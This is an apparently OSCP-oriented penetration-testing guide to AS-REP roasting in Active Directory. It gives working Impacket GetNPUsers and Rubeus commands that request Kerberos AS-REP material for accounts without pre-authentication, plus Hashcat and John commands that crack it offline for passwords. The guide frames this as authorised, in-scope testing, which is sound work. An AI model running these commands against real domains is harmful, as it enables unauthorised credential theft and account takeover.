# AS-REP Roasting

## Objective

Identify domain accounts that do not require Kerberos pre-authentication, request their AS-REP material and audit that material offline for weak passwords.

## 1. How it works

Normally, before the KDC returns the normal AS response, the client must prove knowledge of its password-derived Kerberos key. This is called pre-authentication.

An AD account can be configured with **Do not require Kerberos preauthentication**. When this setting is present, a requester who knows the username may be able to obtain AS-REP material without knowing the account password.

The returned material can be saved and tested offline. Password guesses are not sent to the Domain Controller during the offline cracking stage.

This is **not** a request for a service ticket. It targets the initial AS exchange.

## 2. Prerequisites

- Confirmed DNS domain FQDN.
- Domain Controller IP address or resolvable DC hostname.
- A candidate domain username, or an authorised username list.
- Network reachability to Kerberos on TCP/UDP 88.
- A permitted wordlist for offline password auditing.

You do **not** need a valid domain password for the basic AS-REP check. You do need a candidate username.

If the domain name is unknown, first use [domain discovery](../01-Discovery-and-Enumeration.md#1a-identify-the-domain-when-the-fqdn-is-unknown).

## 3. Identify candidate usernames

Candidate usernames may come from permitted SMB/RPC/LDAP enumeration, files, scripts, application configuration or other lab evidence.

Do not assume every discovered name is a valid domain account. Record where each candidate came from.

## 4. Request AS-REP material with Impacket

### Case A: one known username

**Kali / Linux**

~~~bash
# Request AS-REP material for one candidate account without supplying its password.
impacket-GetNPUsers '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -no-pass -request -format hashcat -outputfile asrep.txt
~~~

Some installations expose the script with its Python filename:

~~~bash
# Alternative executable name for the same Impacket script.
GetNPUsers.py '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -no-pass -request -format hashcat -outputfile asrep.txt
~~~

### Case B: a list of candidate usernames

Create a text file with one username per line, then use:

**Kali / Linux**

~~~bash
# Test the supplied username list and save returned AS-REP material.
impacket-GetNPUsers '__DOMAIN_FQDN__/' -usersfile __USER_LIST_FILE__ -dc-ip __DC_IP__ -no-pass -request -format hashcat -outputfile asrep.txt
~~~

### Command breakdown

| Part | Type | Meaning |
|---|---|---|
| impacket-GetNPUsers / GetNPUsers.py | Tool | Impacket script for checking accounts and requesting AS-REP material |
| __DOMAIN_FQDN__/__USERNAME__ | Target argument | DNS domain and one candidate username |
| __DOMAIN_FQDN__/ | Target argument | DNS domain with no single username; used with a username list |
| -usersfile | Flag | Reads candidate usernames from a file |
| -dc-ip | Flag | Sets the Domain Controller IP address |
| -no-pass | Flag | Does not request or supply a password |
| -request | Flag | Requests AS-REP material rather than only checking account details |
| -format hashcat | Option | Requests Hashcat-compatible output |
| -outputfile | Flag | Saves results to a file |

Replace the full double-underscore placeholders. Do not replace fixed syntax such as -dc-ip or -request.

## 5. Windows alternative: Rubeus

Rubeus can perform the same general check from a Windows foothold with network access to the Domain Controller.

**PowerShell**

~~~powershell
# Request AS-REP roastable material for one candidate domain user.
.\Rubeus.exe asreproast /user:__USERNAME__ /domain:__DOMAIN_FQDN__ /dc:__DC_HOST__ /format:hashcat
~~~

**CMD.exe**

~~~cmd
REM Request AS-REP roastable material for one candidate domain user.
Rubeus.exe asreproast /user:__USERNAME__ /domain:__DOMAIN_FQDN__ /dc:__DC_HOST__ /format:hashcat
~~~

| Part | Type | Meaning |
|---|---|---|
| asreproast | Rubeus action | Runs the AS-REP roasting check/request |
| /user | Option | Candidate account to test |
| /domain | Option | DNS domain FQDN |
| /dc | Option | Domain Controller hostname |
| /format:hashcat | Option | Requests Hashcat-style output where supported by the build |

The shell difference is how the executable is launched from the current directory: PowerShell commonly uses .\, while CMD.exe does not. Rubeus options can vary by build; check the installed build's help.

## 6. Understand the result

- **AS-REP material returned:** the account appears to meet the no-pre-authentication condition. Save the exact output and inspect its format.
- **Pre-authentication required:** this account is not roastable through this condition.
- **User not found:** check username spelling, domain and the source of the candidate.
- **No result:** does not prove that no other domain account is configured without pre-authentication.

The common Hashcat format for RC4/etype 23 begins with $krb5asrep$23$. Other encryption types use different formats. Inspect the prefix before selecting a cracking mode.

## 7. Offline password auditing

For the common etype 23 AS-REP format:

**Kali / Linux, Hashcat**

~~~bash
# Audit etype 23 AS-REP material with Hashcat mode 18200.
hashcat -m 18200 asrep.txt __WORDLIST__

# Display values recovered by the previous audit.
hashcat -m 18200 asrep.txt --show
~~~

**Kali / Linux, John the Ripper**

~~~bash
# Audit AS-REP material with John's Kerberos AS-REP format.
john --format=krb5asrep --wordlist=__WORDLIST__ asrep.txt

# Display any recovered values.
john --show --format=krb5asrep asrep.txt
~~~

Hashcat mode 18200 is for the common $krb5asrep$23$ format. Do not force that mode on material with a different encryption type. Check the hash prefix and the installed cracking tool's format support.

Offline cracking does not send repeated password guesses to the Domain Controller. The AS-REP request itself can still be logged and monitored.

## 8. After a password is recovered

A recovered password is a credential, not proof of privilege.

1. Record the exact account name and domain.
2. Check whether the account is enabled and whether the credential is still valid.
3. Validate the credential against the most relevant in-scope service.
4. Record authentication separately from authorization.
5. Continue enumeration using the account's actual permissions.

Use the [AD Decision Guide](../AD-Decision-Guide.md) for service-by-service credential validation. Do not spray a recovered password across the domain without explicit scope and a known lockout policy.

## 9. Common problems

| Symptom | Checks |
|---|---|
| Unknown domain / realm | Confirm the DNS FQDN; do not substitute an unverified NetBIOS name |
| Cannot find the KDC | Check DC IP, DNS resolution, routing and TCP/UDP 88 reachability |
| Pre-authentication required | This account is not vulnerable to this specific condition |
| No usernames returned | Check list formatting, spelling, domain and whether the list contains domain users |
| Cracking tool rejects the file | Remove non-hash output and select the mode matching the hash prefix |
| No password recovered | The password may not be in the wordlist or may be sufficiently strong |

## OSCP notes

AS-REP Roasting is useful when you have usernames but no valid domain password. It depends on an account configuration, not an SPN. If the account requires pre-authentication, move on to another evidence-backed path.

## References

- [Impacket - GetNPUsers.py](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)
- [Rubeus - Roasting](https://specterops.gitbook.io/ghostpack/rubeus/roasting)
- [Hashcat example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
